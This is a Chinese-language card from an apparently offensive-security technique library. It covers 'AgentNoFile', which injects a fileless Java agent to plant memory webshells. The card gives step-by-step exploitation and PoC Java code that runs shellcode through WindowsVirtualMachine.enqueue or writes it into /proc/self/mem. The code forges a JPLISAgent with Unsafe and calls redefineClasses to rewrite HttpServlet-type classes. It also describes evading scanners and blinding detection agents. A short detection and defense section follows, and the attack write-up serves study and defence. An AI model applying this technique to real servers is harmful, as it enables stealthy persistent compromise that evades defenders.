---
id: web-java-classloader-agentnofile-jni-getcreatedjavavms-jvmtienv
title: AgentNoFile 无文件 Java Agent：Windows enqueue/Linux /proc/self/mem 执行 shellcode 调 JNI_GetCreatedJavaVMs 精确取 JVMTIEnv，伪造 JPLISAgent 后 redefineClasses 植内存马
type: scenario
domain: web
path: web/java/classloader
technique: java-agentnofile-jni-getcreatedjavavms-jvmtienv
aliases:
- AgentNoFile
- JNI_GetCreatedJavaVMs
- 无文件 Agent 注入
- 伪造 JPLISAgent
- WindowsVirtualMachine enqueue
- /proc/self/mem shellcode
- Java Agent 内存马注入
tags:
- java
- jvm
- jvmti
- jplisagent
- instrumentation
- agent
- memshell
- shellcode
- fileless
- unsafe
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V808
  verified_at: '2026-11-15T09:50:40+08:00'
  notes: 已对照原文全文核对（meta images=0，无图片）：Windows WindowsVirtualMachine.enqueue(-1)+x86/x64 shellcode 占位替换、Linux ELF 符号解析+/proc/self/mem 写 Java_java_io_RandomAccessFile_length、JNI_GetCreatedJavaVMs→GetEnv(0x30010200)、Unsafe 伪造 JPLISAgent(+361/+201 置 2)、InstrumentationImpl.redefineClasses、宿主类选择与冰蝎 v4 集成都一致。dedup 判 append_scenario 已 force 新卡，复核理由成立：既有 web-java-classloader-fileless-agent-memshell-jvmti-can-redefine-patch 未公开 jvmtiEnv 获取细节且走生成器/JNDI，本卡核心是 JNI 精确取指针（与 reuse-existing/self-build 卡也互异）。dup-scan 无涉及 pair；原文 JDK8 测试环境，未设 affected_versions。
---

## 一句话结论

已有 Java 代码执行能力时，可不用 attach agent jar、也不用特征字典暴力搜内存：在进程内执行一段 shellcode 调用 JVM 导出的 `JNI_GetCreatedJavaVMs` 拿到 `JavaVM*`，再经 `JavaVM->GetEnv(JVMTI_VERSION_1_2)` 精确取得 `JVMTIEnv*`；用 `Unsafe` 分配内存伪造 `JPLISAgent`（填入 `mJVMTIEnv` 并把能力位 `+361/+201` 置 2），反射构造 `sun.instrument.InstrumentationImpl` 后调用 `redefineClasses`，即可把宿主类（HttpServlet/ServletStubImpl）内存改写为内存马——全程不落文件、不新增类和方法（AgentNoFile，冰蝎 v4.0 已集成）。

## 原理

- **精确获取 JVMTIEnv 的必要性**：前一代无文件 Agent 用特征字典 + 暴力内存搜索 JVMTIEnv 指针；ASLR 下会把非指针数据当指针解引用，触发内存访问异常，OS 直接结束 JVM，概率性崩溃。`JNI_GetCreatedJavaVMs` 是 JVM 导出给 Native 开发者的 API，可稳定返回 `JavaVM*`，再调用 `JavaVM->GetEnv(..., JVMTI_VERSION_1_2=0x30010200, ...)` 得到 `JVMTIEnv*`，无需猜测。
- **Windows 执行 shellcode**：`sun.tools.attach.WindowsVirtualMachine.enqueue(long hProcess, byte[] stub, String cmd, String pipename, Object... args)` 是 native 方法；hProcess=-1 表示向当前进程注入 shellcode。shellcode 依次：取 kernel32 基址 → GetProcAddress → LoadLibraryA("jvm.dll") → GetProcAddress("JNI_GetCreatedJavaVMs") → 调用得到 JavaVM → 调 `[JavaVM->functions+0x30]` 的 GetEnv 写入接收地址；最后恢复栈/寄存器并安全返回，避免进程崩溃。接收地址在 shellcode 里以占位字节 `DCBA/HGFE...` 存在，运行时替换为 `JPLISAgent + pointerLength`。
- **Linux 执行 shellcode**：无原生 enqueue，改用修改 `/proc/self/mem`：解析 `libjvm.so` 的 ELF 动态符号表得 `JNI_GetCreatedJavaVMs` 偏移、`libjava.so` 得 `Java_java_io_RandomAccessFile_length` 偏移，从 `/proc/self/maps` 取加载基址；备份该函数体，把 shellcode 写入其地址，在 Java 层调用 `RandomAccessFile.length()` 触发执行，shellcode 返回的 `JVMTIEnv*` 即作为 long 返回值；随后恢复函数体。
- **伪造 JPLISAgent**：`Unsafe.allocateMemory(0x1000)` 得到内存块，按指针长度把 `native_jvmtienv` 写到 `+8`（32 位为 +4）；再对 `native_jvmtienv + 361`（64 位；32 位为 +201）写字节 2。原因是 `jvmti_RedefineClasses` 会校验 `(*(_BYTE *)jvmtienv + 361) & 2`，置 2 相当于打开 can_redefine_classes 能力位。`JPLISAgent` 其余字段在本路径不被使用，可不填。
- **调用 Instrumentation**：`Class.forName("sun.instrument.InstrumentationImpl")` 取 `(long, boolean, boolean)` 构造器，传入伪造的 JPLISAgent 指针与 true/false 实例化；再反射调用 `redefineClasses(ClassDefinition[])`，用新的宿主类字节码替换已加载类。
- **植入内存马**：选定请求必经的宿主类（`weblogic/servlet/internal/ServletStubImpl`、`javax.servlet.http.HttpServlet`、`jakarta.servlet.http.HttpServlet` 覆盖主流容器），读取其字节码后用 ASM/Javassist 插入 webshell 逻辑（或直接硬编码成品），再走上面的 redefineClasses。由于只改已加载宿主类的方法体，磁盘无文件、JVM 无新增类/方法，基于反射枚举新类的查杀工具看不到；配合 Anti-Attach 还能让后续检测 Agent 致盲。
- **为什么“优雅”**：不依赖目标是否有 attach 权限/临时目录可写，不需要上传 jar/so，不会因暴力搜索而崩溃；例如冰蝎 v4.0 已把该能力集成进内存马注入。

## 触发条件

- 攻击者已能在目标 JVM 进程内执行多行代码（JSP/反序列化/表达式注入等），且与 JVM 同用户权限。
- JDK8 为主（Unsafe 可用、`sun.instrument.InstrumentationImpl` 构造器可反射访问；JDK9+ 模块封装收紧、JDK17+ 基本不可用）。
- Windows：可 `System.loadLibrary("attach")`（jdk 的 attach.dll 可用）；Linux：可读 `/proc/self/maps`、写 `/proc/self/mem`（同进程通常可行）。
- 能选择并取得宿主类字节码（已加载、方法体可改、无 lambda 等 redefine 限制）。
- 无严格 RASP/Agent 监控拦截 Unsafe、redefineClasses、Unsafe 分配与 native 代码修改。

## 利用步骤

1. 取得 JVM 内代码执行能力，选定宿主类（如 `javax.servlet.http.HttpServlet`）。
2. Windows：定义同名 `sun.tools.attach.WindowsVirtualMachine`（含 native enqueue），用 shellcode 补丁占位地址替换为 `JPLISAgent+pointerLength`，`enqueue(-1, buf, ...)` 在当前进程执行 shellcode。
3. Linux：解析 libjvm/libjava 的 ELF 符号与 `/proc/self/maps` 基址，备份 `Java_java_io_RandomAccessFile_length`，用 `/proc/self/mem` 写入 shellcode，调用 `RandomAccessFile.length()` 触发，之后恢复原字节。
4. 取得 `native_jvmtienv` 后，`Unsafe.allocateMemory(0x1000)` 伪造 JPLISAgent，写 `+offset` 指针与 `+361/+201` 能力位=2。
5. 反射构造 `InstrumentationImpl(jplisAgent, true, false)`，调用 `redefineClasses(new ClassDefinition(hostClass, newBytecode))`。
6. 访问任意命中宿主类的请求验证内存马（如执行命令/回显），目标磁盘无 jar/class 落地。

## PoC

关键步骤（精简；完整 shellcode 字节数组见原文）：

```java
// Windows：伪造 JPLISAgent 并触发 shellcode
Unsafe unsafe = /* theUnsafe */;
long JPLISAgent = unsafe.allocateMemory(0x1000);
byte[] stub = {0x48,0x47,0x46,0x45,0x44,0x43,0x42,0x41};
byte[] buf = /* x64 shellcode；其中占位地址被替换为 JPLISAgent+8 */;
buf = replaceBytes(buf, stub, long2ByteArray_Little_Endian(JPLISAgent + 8, 8));
System.loadLibrary("attach");
WindowsVirtualMachine.enqueue(-1, buf, "enqueue", "enqueue"); // hProcess=-1 → 本进程
long native_jvmtienv = unsafe.getLong(JPLISAgent + 8);
unsafe.putByte(native_jvmtienv + 361, (byte) 2);              // 打开 can_redefine_classes（32 位为 +201）

Object inst = Class.forName("sun.instrument.InstrumentationImpl")
    .getDeclaredConstructor(long.class, boolean.class, boolean.class)
    .newInstance(JPLISAgent, true, false);
```

```java
// Linux：把 shellcode 写到 Java_java_io_RandomAccessFile_length，调用 length() 触发
// shellcode: call JNI_GetCreatedJavaVMs; JavaVM->GetEnv(..., 0x30010200, &jvmtienv); return jvmtienv
RandomAccessFile fout = new RandomAccessFile("/proc/self/mem", "rw");
fout.seek(RandomAccessFile_length); fout.write(shellcode); fout.close();
long native_jvmtienv = new RandomAccessFile("/etc/hostname", "r").length(); // 触发并由返回值取指针
// 恢复原函数体，然后同样伪造 JPLISAgent + InstrumentationImpl.redefineClasses
```

```java
// 通用：用改写后的宿主类字节码完成 redefine
ClassDefinition def = new ClassDefinition(Class.forName(className), classBody);
Method m = inst.getClass().getMethod("redefineClasses", ClassDefinition[].class);
m.invoke(inst, new Object[]{ new ClassDefinition[]{ def } });
```

原文给出 Windows（x86/x64）与 Linux 完整 shellcode、ELF 符号解析与 /proc/self/mem 代码，并在环境中验证类热替换成功；本库未复跑。

## 变体与关联

- [[web-java-classloader-fileless-agent-memshell-jvmti-can-redefine-patch]]：无需文件落地的 capability patch + redefineClasses 路线（生成器方式，未公开 jvmtiEnv 获取细节）；本卡补充了精确获取 JVMTIEnv 的 shellcode 方法。
- [[web-java-classloader-agent-self-build-jplisagent-java-vm-method-parse]]：纯 Java 用 `main_vm` 符号 + `setHasRetransformableTransformers` 自建 JPLISAgent，不依赖 shellcode；两条路线可互补。
- [[web-java-classloader-agent-reuse-existing-instrumentation-jvmti-chain]]：复用 JVM 内已有 Agent 的 InstrumentationImpl，无需构造；目标已有 SkyWalking/RASP 时更省事。
- [[web-java-classloader-agent-replace-jplisagent-transform-custom-method]]：伪造/取得 JPLISAgent 后进一步去掉 transform/addTransformer 特征。
- **投递/宿主**：Attach API + agentmain、ASM 改写 Filter、redefine lambda 宿主限制等见同目录其他卡；Behinder v4.0 已集成 AgentNoFile；Anti-Attach 用于防止后续检测 Agent 注入。
- **边界**：JDK17+ 强封装、禁用 Unsafe、RASP 监控 redefineClasses/Unsafe、无 attach.dll 或无法写 /proc/self/mem 时失效；Linux 依赖同进程读写 /proc/self/mem。

## 检测与防御

- **检测**：监控 `sun.misc.Unsafe`（allocateMemory/putByte/getLong）、`sun.instrument.InstrumentationImpl` 构造与 `redefineClasses` 调用；监控 `JNI_GetCreatedJavaVMs`/`GetEnv` 调用、`Native` 库 `attach` 加载、`/proc/self/mem` 写入与 `Java_java_io_RandomAccessFile_length` 函数体被改；JVM 内已加载类字节码与磁盘 class 比对（内存马扫描）；异常 shellcode 特征（LoadLibrary jvm.dll、GetProcAddress 字符串）。
- **防御**：升级 JDK17+ 并启用强封装，禁用 Unsafe/反射访问内部 API；RASP 拦截 redefine/retransform 与 Unsafe 内存操作；限制 Web 进程 attach 权限与 native 库加载；完整性监控 libjvm/libjava 代码段；对 Agent 链与能力位做审计。
- **响应**：重启 JVM 清除内存马，但需同时修复代码执行入口与持久化；排查是否配合 Anti-Attach 阻断了检测 Agent。
